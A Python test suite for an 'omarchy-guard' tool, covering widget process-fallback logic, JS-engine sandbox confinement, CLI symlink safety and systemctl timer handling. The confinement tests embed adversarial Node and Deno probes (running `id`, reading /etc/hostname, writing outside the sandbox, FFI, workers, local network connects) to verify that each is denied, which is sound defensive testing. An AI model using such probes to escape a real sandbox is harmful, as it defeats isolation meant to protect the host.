        return self.MODEL + "\n" + script

    def test_a_check_that_cannot_start_never_leaves_the_button_checking(self):
        """The bug: checkProc had only onExited, which FailedToStart never fires.

        `checking` stayed true forever and the panel said "Checking…" with
        nothing running and no way back.
        """
        script = self.model_js("""
        var p = new Panel(["/bundled/omarchy-guard", "/link/omarchy-guard"], [])
        p.refresh(); p.drain()
        p.runCheck(); p.drain()
        console.log(JSON.stringify({checking: p.checking, pending: p.checkPending,
                                    error: p.checkError, exhausted: p.exeExhausted}))
        """)
        for _engine, out in self.each(script):
            self.assertFalse(out["checking"], "the button is stuck on Checking…")
            self.assertFalse(out["pending"])
            self.assertTrue(out["exhausted"])
            self.assertIn("could not be found", out["error"])

    def test_a_check_that_fails_to_start_retries_the_next_candidate(self):
        script = self.model_js("""
        var p = new Panel(["/bundled/omarchy-guard", "/link/omarchy-guard"],
                          ["/link/omarchy-guard"])
        p.refresh(); p.drain()
        p.runCheck(); p.drain()
        console.log(JSON.stringify({
          checkLaunches: p.launchedBy("check"),
          checking: p.checking, error: p.checkError}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["checkLaunches"], ["/link/omarchy-guard"])
            self.assertFalse(out["checking"])
            self.assertEqual(out["error"], "")

    def test_a_nonzero_exit_never_triggers_a_fallback(self):
        """A program that really ran has answered; trying another is wrong.

        Driven with a genuine non-zero exit, not just a clean one: the failure
        mode is treating "it ran and returned 1" as "it could not be started".
        """
        script = self.model_js("""
        var p = new Panel(["/bundled/omarchy-guard", "/link/omarchy-guard"],
                          ["/bundled/omarchy-guard"], 1)
        p.refresh(); p.drain()
        p.runCheck(); p.drain()
        console.log(JSON.stringify({
          summaryLaunches: p.launchedBy("summary"),
          checkLaunches: p.launchedBy("check"),
          index: p.exeIndex, gaveUp: p.gaveUp}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["index"], 0, "resolution moved on a real exit")
            self.assertEqual(out["gaveUp"], 0, "a real exit exhausted the candidates")
            self.assertEqual(set(out["summaryLaunches"]), {"/bundled/omarchy-guard"})
            self.assertEqual(out["checkLaunches"], ["/bundled/omarchy-guard"])

    # ---- the FailedToStart loop this ordering exists to prevent --------------

    def test_candidate_zero_failing_to_start_advances_to_candidate_one(self):
        script = self.model_js("""
        var p = new Panel(["/a", "/b"], ["/b"])
        p.refresh(); p.drain()
        console.log(JSON.stringify({
          launches: p.launchedBy("summary"),
          index: p.exeIndex,
          launchIndex: p.procs.summary.launchIndex,
          gaveUp: p.gaveUp, loaded: p.loaded}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["launches"], ["/a", "/b"])
            self.assertEqual(out["index"], 1)
            self.assertEqual(out["launchIndex"], 1,
                             "the retry was recorded against the old candidate")
            self.assertEqual(out["gaveUp"], 0)
            self.assertTrue(out["loaded"])

    def test_candidate_one_failing_to_start_exhausts_exactly_once(self):
        """The confirmed loop: nothing is launchable, so the list must run out.

        With the attempt state reset from a running=true handler, the second
        candidate is judged against the first candidate's index, decideOnStopped
        answers "retry" again, and the deferred relaunch re-queues candidate one
        forever. The model's drain guard turns that into a thrown error.
        """
        script = self.model_js("""
        var p = new Panel(["/a", "/b"], [])
        p.refresh(); p.drain()
        console.log(JSON.stringify({
          launches: p.launchedBy("summary"),
          index: p.exeIndex, gaveUp: p.gaveUp,
          exhausted: p.exeExhausted, error: p.loadError}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["launches"], ["/a", "/b"],
                             "each candidate must be tried exactly once")
            self.assertEqual(out["gaveUp"], 1, "resolution must run out exactly once")
            self.assertTrue(out["exhausted"])
            self.assertIn("could not be found", out["error"])

    def test_a_single_candidate_that_cannot_start_exhausts_immediately(self):
        script = self.model_js("""
        var p = new Panel(["/only"], [])
        p.refresh(); p.drain()
        console.log(JSON.stringify({
          launches: p.launchedBy("summary"), gaveUp: p.gaveUp}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["launches"], ["/only"])
            self.assertEqual(out["gaveUp"], 1)

    def test_the_attempt_state_is_set_before_the_launch_not_after(self):
        """beginAttempt is what makes the loop above terminate."""
        script = """
        console.log(JSON.stringify({
          first:  beginAttempt(0, 0),
          second: beginAttempt(1, 1)
        }))
        """
        for _engine, out in self.each(script):
            self.assertEqual(out["first"],
                             {"launchIndex": 0, "sawExit": False, "token": 1})
            self.assertEqual(out["second"],
                             {"launchIndex": 1, "sawExit": False, "token": 2})

    def test_summary_and_check_do_not_share_the_did_it_exit_flag(self):
        """One shared flag let a summary exit mask a check FailedToStart.

        Here the summary settles on the second candidate and exits cleanly; the
        check is then launched against an executable that cannot start. With a
        shared flag the check would see the summary's `true` and report success.
        """
        script = self.model_js("""
        var p = new Panel(["/a", "/b"], ["/b"])
        p.refresh(); p.drain()
        var summaryExited = p.procs.summary.sawExit
        // The check's own candidate becomes unlaunchable underneath it.
        p.launchable = []
        p.runCheck(); p.drain()
        console.log(JSON.stringify({
          summarySawExit: summaryExited,
          checkSawExit: p.procs.check.sawExit,
          checking: p.checking, error: p.checkError}))
        """)
        for _engine, out in self.each(script):
            self.assertTrue(out["summarySawExit"])
            self.assertFalse(out["checkSawExit"], "the flag is shared between processes")
            self.assertFalse(out["checking"])
            self.assertIn("could not be found", out["error"])

    def test_a_superseded_retry_never_launches(self):
        """A deferral queued by an older attempt must be dropped, not run.

        Without the token the relaunch fires whenever Qt gets round to it, on
        top of whatever the process is doing by then — the model throws on a
        double launch, so a leaked deferral shows up as an error rather than a
        wrong-looking list.
        """
        script = self.model_js("""
        var p = new Panel(["/a", "/b"], ["/b"])
        p.refresh()                          // /a fails to start; one deferral
        var queued = p.deferred.slice()
        p.deferred = queued.concat(queued)   // and it is queued twice over
        p.procs.summary.token += 1           // ...then superseded by a newer attempt
        p.drain()
        console.log(JSON.stringify({
          launches: p.launches.map(function(l) { return l[1] }),
          index: p.exeIndex}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["launches"], ["/a"],
                             "a superseded deferred retry launched anyway")

    def test_a_queued_retry_is_dropped_when_the_process_is_running_again(self):
        script = self.model_js("""
        var p = new Panel(["/a", "/b"], ["/b"])
        p.refresh()                          // /a fails to start; one deferral
        p.procs.summary.running = true       // it started again in the meantime
        p.drain()
        console.log(JSON.stringify({
          launches: p.launches.map(function(l) { return l[1] })}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["launches"], ["/a"],
                             "a running Process was relaunched")

    def test_the_live_retry_does_launch_the_next_candidate(self):
        """The counterpart: the guards must not drop a retry that is still valid."""
        script = self.model_js("""
        var p = new Panel(["/a", "/b"], ["/b"])
        p.refresh(); p.drain()
        console.log(JSON.stringify({
          launches: p.launches.map(function(l) { return l[1] }),
          loaded: p.loaded}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["launches"], ["/a", "/b"])
            self.assertTrue(out["loaded"])

    def test_a_check_requested_before_resolution_settles_waits_for_it(self):
        """Check must not race executable resolution to a discarded candidate."""
        script = self.model_js("""
        var p = new Panel(["/a", "/b"], ["/b"])
        p.runCheck()                       // nothing has resolved yet
        var pendingImmediately = p.checkPending
        p.drain()
        if (p.pendingStart) { p.pendingStart = false; p.checking = true; p.start("check") }
        p.drain()
        console.log(JSON.stringify({
          pendingImmediately: pendingImmediately,
          launches: p.launches, error: p.checkError}))
        """)
        for _engine, out in self.each(script):
            self.assertTrue(out["pendingImmediately"],
                            "the check started before the executable was known")
            self.assertEqual(out["launches"][0], ["summary", "/a"])
            self.assertEqual(out["launches"][-1][0], "check")
            self.assertEqual(out["launches"][-1][1], "/b",
                             "the check ran a candidate resolution had discarded")

    def test_a_refresh_never_relaunches_a_running_summary(self):
        script = self.model_js("""
        var p = new Panel(["/a"], ["/a"])
        p.procs.summary.running = true
        p.refresh()                        // must be a no-op
        console.log(JSON.stringify({launches: p.launches}))
        """)
        for _engine, out in self.each(script):
            self.assertEqual(out["launches"], [])


class TestJsEngineConfinement(JsEngineMixin, GuardTestCase):
    """Every engine used to execute the widget's JS must be actually confined.

    Each engine gets its own adversarial harness written in its own API — a
    Node-shaped `require(...)` probe under Deno merely raises ReferenceError,
    which would make an unconfined Deno look confined. Assertions check for the
    engine's *permission* error specifically: both markers below were verified
    against a permitted run (Node reports ECONNREFUSED, Deno ConnectionRefused
    once network access is granted), so neither can be produced by an ordinary
    connection or command failure.
    """

    JS = REPO_ROOT / "widget" / "ExeFallback.js"

    NODE_ADVERSARY = r"""
    const out = {};
    const label = (e) => "denied:" + ((e && (e.code || e.name)) || String(e));
    const probe = (k, f) => { try { f(); out[k] = "ALLOWED" } catch (e) { out[k] = label(e) } };
    probe("fs_write", () => require("fs").writeFileSync(TARGET, "escaped"));
    probe("fs_read_other", () => require("fs").readFileSync("/etc/hostname"));
    probe("child_process", () => require("child_process").execSync("id"));
    probe("worker", () => new (require("worker_threads").Worker)("", { eval: true }));
    probe("addons_ffi", () => process.dlopen({ exports: {} }, "/usr/lib/libc.so.6"));
    probe("wasi", () => new (require("wasi").WASI)({ version: "preview1" }));
    probe("inspector", () => require("inspector").open(0));
    let finished = false;
    const finish = () => {
      if (finished) return;
      finished = true;
      console.log(JSON.stringify(out));
      process.exit(0);
    };
    try {
      const s = require("net").connect(80, "127.0.0.1");
      s.on("error", (e) => { out.net = label(e); finish() });
      s.on("connect", () => { out.net = "ALLOWED"; s.destroy(); finish() });
    } catch (e) { out.net = label(e); finish() }
    setTimeout(() => { out.net = out.net || "TIMEOUT"; finish() }, 8000);
    """

    # Deliberately probes port 80, not a low unused port: Deno refuses fetch to
    # port 1 with "Requests to port 1 are blocked" *even with* --allow-net, so a
    # probe there would report a denial that proves nothing about permissions.
    DENO_ADVERSARY = r"""
    const out = {};
    const label = (e) =>
      "denied:" + ((e && (e.name || (e.constructor && e.constructor.name))) || String(e));
    const probe = (k, f) => { try { f(); out[k] = "ALLOWED" } catch (e) { out[k] = label(e) } };
    probe("fs_write", () => Deno.writeTextFileSync(TARGET, "escaped"));
    probe("fs_read_other", () => Deno.readTextFileSync("/etc/hostname"));
    probe("child_process", () => new Deno.Command("id").outputSync());
    probe("addons_ffi", () => Deno.dlopen("/usr/lib/libc.so.6", {}));
    probe("env", () => Deno.env.get("HOME"));
    try { await fetch("http://127.0.0.1:80/"); out.net = "ALLOWED" }
    catch (e) { out.net = label(e) }
    try { await Deno.connect({ hostname: "127.0.0.1", port: 80 }); out.net_socket = "ALLOWED" }
    catch (e) { out.net_socket = label(e) }
    // Deno has no flag that forbids constructing a Worker from a data: URL, so
    // what is asserted is the property that matters: a worker inherits this
    // process's (empty) permission set and can therefore do nothing.
    const workerCode =
      'try{Deno.writeTextFileSync(' + JSON.stringify(TARGET + ".worker") +
      ',"x");postMessage("ALLOWED")}catch(e){postMessage("denied:"+(e.name||"?"))}';
    let worker = null;
    out.worker = await new Promise((resolve) => {
      const t = setTimeout(() => resolve("denied:no-message"), 5000);
      try {
        worker = new Worker("data:application/javascript," + encodeURIComponent(workerCode),
                            { type: "module" });
        worker.onmessage = (e) => { clearTimeout(t); resolve(e.data) };
        worker.onerror = (e) => { clearTimeout(t); e.preventDefault(); resolve("denied:worker-error") };
      } catch (e) { clearTimeout(t); resolve(label(e)) }
    });
    if (worker) worker.terminate();
    console.log(JSON.stringify(out));
    """

    ADVERSARY = {"node": NODE_ADVERSARY, "deno": DENO_ADVERSARY}

    # Every vector each engine's harness must show denied.
    VECTORS = {
        "node": ("fs_write", "fs_read_other", "child_process", "worker",
                 "addons_ffi", "wasi", "inspector", "net"),
        "deno": ("fs_write", "fs_read_other", "child_process", "addons_ffi",
                 "env", "net", "net_socket", "worker"),
    }

    def run_adversary(self, engine):
        escape = self.tmp / f"{engine}-ESCAPED-must-not-exist"
        harness = self.tmp / f"{engine}-adversary.js"
        harness.write_text(
            f"const TARGET = {json.dumps(str(escape))};\n" + self.ADVERSARY[engine])
        proc = self.run_engine(engine, harness)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        return json.loads(proc.stdout.strip().splitlines()[-1]), escape

    def test_both_installed_engines_are_actually_exercised(self):
        """A skip is fine; silently testing only one engine is not."""
        installed = sorted(n for n in ("node", "deno") if shutil.which(n))
        self.assertEqual(sorted(self.ENGINES), installed,
                         "an installed engine is not being tested")
        if not installed:
            self.skipTest("no JS engine (node/deno) available")

    def test_every_vector_is_denied_by_the_permission_system(self):
        for engine in self.engines():
            with self.subTest(engine=engine):
                out, escape = self.run_adversary(engine)
                for vector in self.VECTORS[engine]:
                    marker = self.denial_marker(engine, vector)
                    self.assertIn(vector, out, f"{engine}: {vector} was never probed")
                    self.assertTrue(out[vector].startswith("denied"),
                                    f"{engine}: {vector} -> {out[vector]}")
                    self.assertIn(marker, out[vector],
                                  f"{engine}: {vector} failed, but not as a "
                                  f"permission denial ({out[vector]})")
                self.assertFalse(escape.exists(), f"{engine} wrote outside its sandbox")
                self.assertFalse(Path(str(escape) + ".worker").exists(),
                                 f"{engine}: a worker wrote outside the sandbox")

    def test_the_harness_is_written_in_the_engines_own_api(self):
        """The finding: a Node-shaped probe under Deno proves nothing."""
        self.assertNotIn("require(", self.DENO_ADVERSARY,
                         "a Deno probe using require() only raises ReferenceError")
        self.assertIn("Deno.writeTextFileSync", self.DENO_ADVERSARY)
        self.assertIn("Deno.Command", self.DENO_ADVERSARY)
        self.assertIn("Deno.dlopen", self.DENO_ADVERSARY)
        self.assertIn("new Worker", self.DENO_ADVERSARY)
        self.assertIn("fetch(", self.DENO_ADVERSARY)
        self.assertIn("require(", self.NODE_ADVERSARY)

    def test_a_denial_marker_cannot_be_produced_by_a_mere_failure(self):
        """`ReferenceError` and friends must not be accepted as a denial."""
        for engine in self.engines():
            with self.subTest(engine=engine):
                for impostor in ("denied:ReferenceError", "denied:TypeError",
                                 "denied:ECONNREFUSED", "denied:ConnectionRefused"):
                    self.assertNotIn(self.DENIAL_MARKER[engine], impostor)

    def test_the_invocation_grants_nothing_beyond_the_harness(self):
        for engine in self.engines():
            with self.subTest(engine=engine):
                argv = self.engine_argv(engine, self.tmp / "x.js")
                grants = [a for a in argv if a.startswith("--allow-")]
                if engine == "deno":
                    self.assertIn("--no-prompt", argv)
                    self.assertEqual(grants, [], "deno needs no grant at all")
                    for hermetic in ("--no-config", "--no-lock", "--no-npm", "--no-remote"):
                        self.assertIn(hermetic, argv)
                else:
                    self.assertIn("--permission", argv)
                    self.assertEqual(grants, [f"--allow-fs-read={self.tmp / 'x.js'}"],
                                     "only the harness read grant may be present")
                for forbidden in ("--allow-child-process", "--allow-worker",
                                  "--allow-net", "--allow-fs-write", "--allow-addons",
                                  "--allow-ffi", "--allow-wasi", "--allow-inspector",
                                  "--allow-run", "--allow-all", "-A", "--allow-env",
                                  "--allow-sys", "--allow-read", "--allow-write",
                                  "--allow-import"):
                    self.assertNotIn(forbidden, argv)

    def test_the_engine_gets_no_stdin_and_a_minimal_environment(self):
        source = inspect.getsource(JsEngineMixin.run_engine)
        self.assertIn("stdin=subprocess.DEVNULL", source)
        self.assertIn("close_fds=True", source)
        self.assertIn('env={"PATH": "/usr/bin", "NO_COLOR": "1"}', source)

    def test_the_engine_really_has_no_stdin(self):
        for engine in self.engines():
            with self.subTest(engine=engine):
                script = self.tmp / f"{engine}-stdin.js"
                if engine == "deno":
                    script.write_text(
                        "const b = new Uint8Array(16);\n"
                        "let n = null;\n"
                        "try { n = Deno.stdin.readSync(b) } catch (e) { n = e.name }\n"
                        "console.log(JSON.stringify({read: n}))\n")
                else:
                    script.write_text(
                        "let r = null;\n"
                        "try { r = require('fs').readFileSync(0, 'utf8') }\n"
                        "catch (e) { r = e.code || e.name }\n"
                        "console.log(JSON.stringify({read: r}))\n")
                proc = self.run_engine(engine, script)
                self.assertEqual(proc.returncode, 0, proc.stderr)
                result = json.loads(proc.stdout.strip().splitlines()[-1])["read"]
                self.assertIn(result, (None, "", 0),
                              f"{engine} read something from stdin: {result!r}")


class TestPanelProcessWiring(GuardTestCase):
    """What the JS model proves about the logic, this proves about the QML.

    Quickshell is not available here, so the signal order, `Qt.callLater` and
    the Process objects themselves cannot be executed — see the class docstring
    of TestExeFallbackDecisions for the model that stands in for them. What is
    checkable statically is that Panel.qml is wired to the functions that model
    describes, and these assertions do exactly that and claim nothing more.
    """

    def panel(self):
        return (REPO_ROOT / "widget" / "Panel.qml").read_text()

    def process_block(self, proc_id):
        """The body of the `Process { id: <proc_id> ... }` element."""
        src = self.panel()
        start = src.index(f"id: {proc_id}")
        start = src.rindex("Process {", 0, start)
        depth, i, j = 0, src.index("{", start), src.index("{", start)
        while j < len(src):
            if src[j] == "{":
                depth += 1
            elif src[j] == "}":
                depth -= 1
                if depth == 0:
                    return src[i:j + 1]
            j += 1
        raise AssertionError(f"unterminated Process block for {proc_id}")

    def test_panel_imports_and_uses_the_shipped_module(self):
        """The tested file must be the one the QML actually loads."""
        panel = self.panel()
        self.assertIn('import "ExeFallback.js" as ExeFallback', panel)
        for fn in ("decideOnStopped", "advanceFrom", "deferredRetryIsStale"):
            self.assertIn(f"ExeFallback.{fn}", panel,
                          f"{fn} is shipped but not used by the QML")

    def test_every_shipped_function_is_used(self):
        js = (REPO_ROOT / "widget" / "ExeFallback.js").read_text()
        shipped = set(re.findall(r"^function (\w+)", js, re.M))
        self.assertTrue(shipped)
        for fn in shipped:
            self.assertIn(f"ExeFallback.{fn}", self.panel(), f"{fn} is dead code")

    def test_panel_does_not_key_the_fallback_off_exit_codes(self):
        panel = self.panel()
        self.assertNotIn("code === 127", panel)
        self.assertNotIn("code === 126", panel)

    def test_both_processes_watch_running_not_only_exited(self):
        """checkProc had only onExited, which FailedToStart never delivers."""
        for proc_id in ("summaryProc", "checkProc"):
            with self.subTest(process=proc_id):
                block = self.process_block(proc_id)
                self.assertIn("onRunningChanged", block)
                self.assertIn("onExited", block)

    def code(self):
        """Panel.qml with `//` comments removed.

        A source-level assertion that a name is *absent* is otherwise satisfied
        by a comment explaining why it was removed.
        """
        return "\n".join(re.sub(r"//.*$", "", line)
                          for line in self.panel().splitlines())

    def test_the_did_it_exit_flag_is_per_process(self):
        panel = self.panel()
        self.assertNotIn("exeSawExit", self.code(), "the shared flag must be gone")
        self.assertIn("property bool summarySawExit", panel)
        self.assertIn("property bool checkSawExit", panel)
        self.assertIn("root.summarySawExit", self.process_block("summaryProc"))
        self.assertIn("root.checkSawExit", self.process_block("checkProc"))
        self.assertNotIn("checkSawExit", self.process_block("summaryProc"))
        self.assertNotIn("summarySawExit", self.process_block("checkProc"))

    def test_the_attempt_state_is_set_before_the_launch(self):
        """FailedToStart emits no running=true, so a handler-based reset is
        skipped on exactly the attempts that need it — which is how the second
        candidate ended up judged against the first candidate's index."""
        panel = self.panel()
        for helper, prop, proc_id in (("launchSummary", "summaryLaunchIndex", "summaryProc"),
                                      ("launchCheck", "checkLaunchIndex", "checkProc")):
            with self.subTest(helper=helper):
                body = panel[panel.index(f"function {helper}"):]
                body = body[:body.index("\n  }")]
                self.assertIn(f"property int {prop}", panel)
                self.assertIn("ExeFallback.beginAttempt(root.exeIndex", body)
                self.assertIn(f"root.{prop} = a.launchIndex", body)
                self.assertIn(f"{proc_id}.running = true", body)
                # ...and the assignment comes after the state, not before it.
                self.assertLess(body.index("a.launchIndex"),
                                body.index(f"{proc_id}.running = true"))

    def test_no_running_true_handler_resets_attempt_state(self):
        for proc_id in ("summaryProc", "checkProc"):
            with self.subTest(process=proc_id):
                block = self.process_block(proc_id)
                handler = block[block.index("onRunningChanged"):]
                handler = handler[:handler.index("\n    }")]
                self.assertIn("if (running) return", handler)
                for stale in ("LaunchIndex =", "SawExit = false"):
                    self.assertNotIn(stale, handler,
                                     "attempt state is reset from a signal "
                                     "FailedToStart never emits")

    def test_running_is_only_ever_assigned_by_the_launch_helpers(self):
        """One entry point per Process, so no caller can skip beginAttempt."""
        code = self.code()
        assignments = [ln.strip() for ln in code.splitlines()
                       if "running = true" in ln]
        self.assertEqual(sorted(assignments),
                         ["checkProc.running = true", "summaryProc.running = true"])
        for helper, assignment in (("launchSummary", "summaryProc.running = true"),
                                   ("launchCheck", "checkProc.running = true")):
            body = code[code.index(f"function {helper}"):]
            body = body[:body.index("\n  }")]
            self.assertIn(assignment, body)

    def test_a_failed_check_launch_clears_checking(self):
        panel = self.panel()
        handler = panel[panel.index("function handleCheckStopped"):]
        handler = handler[:handler.index("\n  }")]
        self.assertIn("root.checking = false", handler,
                      "a check that cannot start must not leave the button Checking…")
        self.assertIn("root.checkError", handler)

    def test_deferred_retries_are_token_guarded(self):
        panel = self.panel()
        for handler_name, token, launcher in (
                ("handleSummaryStopped", "summaryToken", "root.launchSummary()"),
                ("handleCheckStopped", "checkToken", "root.launchCheck()")):
            with self.subTest(handler=handler_name):
                body = panel[panel.index(f"function {handler_name}"):]
                body = body[:body.index("\n  }")]
                self.assertIn("Qt.callLater", body)
                self.assertIn(f"var token = root.{token}", body)
                self.assertIn("ExeFallback.deferredRetryIsStale(token,", body)
                # The retry goes through the launcher, which bumps the token —
                # so a callback queued by a superseded attempt sees a mismatch.
                self.assertIn(launcher, body)

    def test_nothing_relaunches_a_running_process(self):
        panel = self.panel()
        self.assertIn("if (summaryProc.running) return", panel)
        self.assertIn("if (checkProc.running) return", panel)

    def test_check_waits_for_executable_resolution(self):
        panel = self.panel()
        body = panel[panel.index("function runCheck"):]
        body = body[:body.index("\n  }")]
        self.assertIn("root.exeResolved", body)
        self.assertIn("root.checkPending = true", body)
        self.assertIn("root.exeExhausted", body)

    def test_the_button_reflects_a_pending_check(self):
        self.assertIn("(root.checking || root.checkPending) ? \"Checking…\"", self.panel())

    def test_the_check_error_is_displayed_somewhere(self):
        bodies = [body for _line, body in qml_text_elements(self.panel())]
        self.assertTrue(any("root.checkError" in b and "text:" in b for b in bodies),
                        "checkError is set but never shown")


class TestSetupCli(MarketplaceTestCase):
    """~/.local/bin/omarchy-guard is the user's path; never clobber it."""

    def link(self):
        return self.home / ".local/bin/omarchy-guard"

    def run_setup(self):
        out = io.StringIO()
        real, sys.stdout = sys.stdout, out
        try:
            return og.cmd_setup_cli(types.SimpleNamespace()), out.getvalue()
        finally:
            sys.stdout = real

    def test_creates_the_link_when_absent(self):
        rc, _out = self.run_setup()
        self.assertEqual(rc, 0)
        self.assertTrue(self.link().is_symlink())
        self.assertEqual(self.link().resolve(), GUARD.resolve())

    def test_creates_local_bin_if_missing(self):
        self.assertFalse((self.home / ".local/bin").exists())
        self.run_setup()
        self.assertTrue((self.home / ".local/bin").is_dir())

    def test_is_idempotent_when_already_correct(self):
        self.run_setup()
        rc, out = self.run_setup()
        self.assertEqual(rc, 0)
        self.assertIn("already points at this installation", out)
        self.assertTrue(self.link().is_symlink())

    def test_has_no_force_flag(self):
        """A force bypass is exactly the destructive path this must not offer."""
        parser = og.build_parser()
        action = parser._subparsers._group_actions[0].choices["setup-cli"]
        flags = [o for a in action._actions for o in a.option_strings]
        for banned in ("--force", "-f", "--overwrite"):
            self.assertNotIn(banned, flags)
        self.assertNotIn("force", og.cmd_setup_cli.__code__.co_varnames)

    def test_refuses_an_unrelated_regular_file(self):
        self.link().parent.mkdir(parents=True)
        self.link().write_text("someone else's binary")
        with self.assertRaises(og.GuardError) as cm:
            self.run_setup()
        self.assertIn("already exists and is a file", str(cm.exception))
        self.assertEqual(self.link().read_text(), "someone else's binary")

    def test_refuses_a_directory(self):
        self.link().mkdir(parents=True)
        with self.assertRaises(og.GuardError) as cm:
            self.run_setup()
        self.assertIn("directory", str(cm.exception))
        self.assertTrue(self.link().is_dir())

    def test_refuses_a_link_to_another_installation(self):
        other = self.tmp / "other-omarchy-guard"
        other.write_text("#!/bin/sh\n")
        self.link().parent.mkdir(parents=True)
        self.link().symlink_to(other)
        with self.assertRaises(og.GuardError) as cm:
            self.run_setup()
        self.assertIn("not this installation", str(cm.exception))
        self.assertEqual(self.link().resolve(), other.resolve())

    def test_refuses_a_dangling_link(self):
        self.link().parent.mkdir(parents=True)
        self.link().symlink_to(self.tmp / "gone")
        with self.assertRaises(og.GuardError) as cm:
            self.run_setup()
        self.assertIn("dangling", str(cm.exception))
        self.assertTrue(self.link().is_symlink(), "the link must survive the refusal")

    def test_symlink_creation_is_atomic_against_a_race(self):
        """If a path appears between the check and the create, the create must
        fail rather than overwrite: os.symlink never replaces an existing path."""
        self.link().parent.mkdir(parents=True)
        real_symlink = os.symlink
        state = {"raced": False}

        def racing_symlink(src, dst, **kw):
            if not state["raced"]:
                state["raced"] = True
                pathlib_dst = Path(dst)
                pathlib_dst.write_text("winner")   # someone else got there first
            return real_symlink(src, dst, **kw)

        og.os.symlink = racing_symlink
        self.addCleanup(lambda: setattr(og.os, "symlink", real_symlink))
        with self.assertRaises(og.GuardError) as cm:
            self.run_setup()
        self.assertIn("appeared while linking", str(cm.exception))
        self.assertEqual(self.link().read_text(), "winner", "must not be overwritten")

    def test_warns_when_local_bin_is_not_on_path(self):
        os.environ["PATH"] = "/usr/bin"
        _rc, out = self.run_setup()
        self.assertIn("not on your $PATH", out)

    def test_no_warning_when_local_bin_is_on_path(self):
        os.environ["PATH"] = str(self.home / ".local/bin") + ":/usr/bin"
        _rc, out = self.run_setup()
        self.assertNotIn("not on your $PATH", out)


class TestUninstallCli(MarketplaceTestCase):
    def link(self):
        return self.home / ".local/bin/omarchy-guard"

    def run_uninstall(self):
        out = io.StringIO()
        real, sys.stdout = sys.stdout, out
        try:
            return og.cmd_uninstall_cli(types.SimpleNamespace()), out.getvalue()
        finally:
            sys.stdout = real

    def test_idempotent_when_absent(self):
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertIn("nothing to remove", out)

    def test_removes_only_its_own_link(self):
        self.link().parent.mkdir(parents=True)
        self.link().symlink_to(GUARD.resolve())
        rc, _out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertFalse(self.link().is_symlink())
        self.assertTrue(GUARD.is_file(), "the executable itself must survive")

    def test_refuses_a_regular_file(self):
        self.link().parent.mkdir(parents=True)
        self.link().write_text("not ours")
        with self.assertRaises(og.GuardError) as cm:
            self.run_uninstall()
        self.assertIn("regular file", str(cm.exception))
        self.assertTrue(self.link().exists())

    def test_refuses_a_directory(self):
        self.link().mkdir(parents=True)
        with self.assertRaises(og.GuardError) as cm:
            self.run_uninstall()
        self.assertIn("directory", str(cm.exception))
        self.assertTrue(self.link().is_dir())

    def test_refuses_a_dangling_link(self):
        self.link().parent.mkdir(parents=True)
        self.link().symlink_to(self.tmp / "gone")
        with self.assertRaises(og.GuardError) as cm:
            self.run_uninstall()
        self.assertIn("dangling", str(cm.exception))
        self.assertTrue(self.link().is_symlink())

    def test_refuses_a_link_to_another_executable(self):
        other = self.tmp / "other-guard"
        other.write_text("#!/bin/sh\n")
        self.link().parent.mkdir(parents=True)
        self.link().symlink_to(other)
        with self.assertRaises(og.GuardError) as cm:
            self.run_uninstall()
        self.assertIn("not this installation", str(cm.exception))
        self.assertTrue(other.is_file(), "another installation must be untouched")

    def test_never_deletes_through_the_link(self):
        """unlink() removes the link; the target must still exist afterwards."""
        target_copy = self.tmp / "guard-copy"
        target_copy.write_text((REPO_ROOT / "omarchy-guard").read_text()[:100])
        self.link().parent.mkdir(parents=True)
        self.link().symlink_to(GUARD.resolve())
        self.run_uninstall()
        self.assertTrue(GUARD.is_file())
        self.assertTrue(target_copy.is_file())


class TestUninstallTimer(MarketplaceTestCase):
    """Active and enabled are separate states, and failure must be recoverable.

    `systemctl is-active`/`is-enabled` exit non-zero for a genuinely inactive or
    disabled unit *and* for a bus error, a permission problem, a timeout or a
    missing unit. The exit code alone therefore cannot answer the question, and
    reading it as "inactive" is how a still-running timer loses the unit files
    that would let anyone stop it later. These stubs always supply the state
    word, because the real systemctl does.
    """

    # Real `systemctl --user` output for each situation, as stdout/stderr pairs.
    ACTIVE = ("active\n", "")
    INACTIVE = ("inactive\n", "")
    FAILED = ("failed\n", "")
    ENABLED = ("enabled\n", "")
    DISABLED = ("disabled\n", "")
    STATIC = ("static\n", "")
    # `is-enabled` on a unit with no unit file at all. Two shapes exist in the
    # wild and both are covered: systemd 257 on this machine prints "not-found"
    # on stdout with exit 4, while older versions print nothing and explain on
    # stderr. Neither may be mistaken for a bus error, which also says "No such
    # file or directory" but about the bus rather than the unit.
    NOT_FOUND = ("not-found\n", "")
    NO_UNIT_FILE = ("", "Failed to get unit file state for omarchy-guard-check.timer: "
                        "No such file or directory\n")
    # The user bus is unreachable: non-zero, nothing recognisable on stdout.
    BUS_ERROR = ("", "Failed to connect to bus: No such file or directory\n")

    def setUp(self):
        super().setUp()
        self.unit_dir = self.home / ".config/systemd/user"
        self.unit_dir.mkdir(parents=True)
        self.calls = []

    def stub_systemctl(self, results, query_results=None):
        """results maps a systemctl verb -> (returncode, stdout, stderr).

        `query_results`, when given, replaces `results` for every is-active /
        is-enabled query after the first pair — that is what the post-condition
        verification sees, so "stop said OK but the timer is still running" is
        expressible.
        """
        queries = {"is-active": 0, "is-enabled": 0}

        def fake_run(argv, **kwargs):
            self.calls.append(list(argv))
            self.assertEqual(argv[0], "systemctl")
            self.assertEqual(argv[1], "--user")
            verb = argv[2]
            table = results
            if query_results is not None and verb in queries:
                if queries[verb] > 0:
                    table = query_results
                queries[verb] += 1
            rc, out, err = table.get(verb, (0, "", ""))
            return subprocess_result(argv, rc, err, out)

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))

    @staticmethod
    def state(word_pair, returncode=None):
        """(rc, stdout, stderr) for one of the canned systemctl replies."""
        out, err = word_pair
        if returncode is None:
            returncode = 0 if out.strip() in ("active", "enabled") else 1
        return (returncode, out, err)

    def running_and_enabled(self, **overrides):
        table = {"is-active": self.state(self.ACTIVE),
                 "is-enabled": self.state(self.ENABLED)}
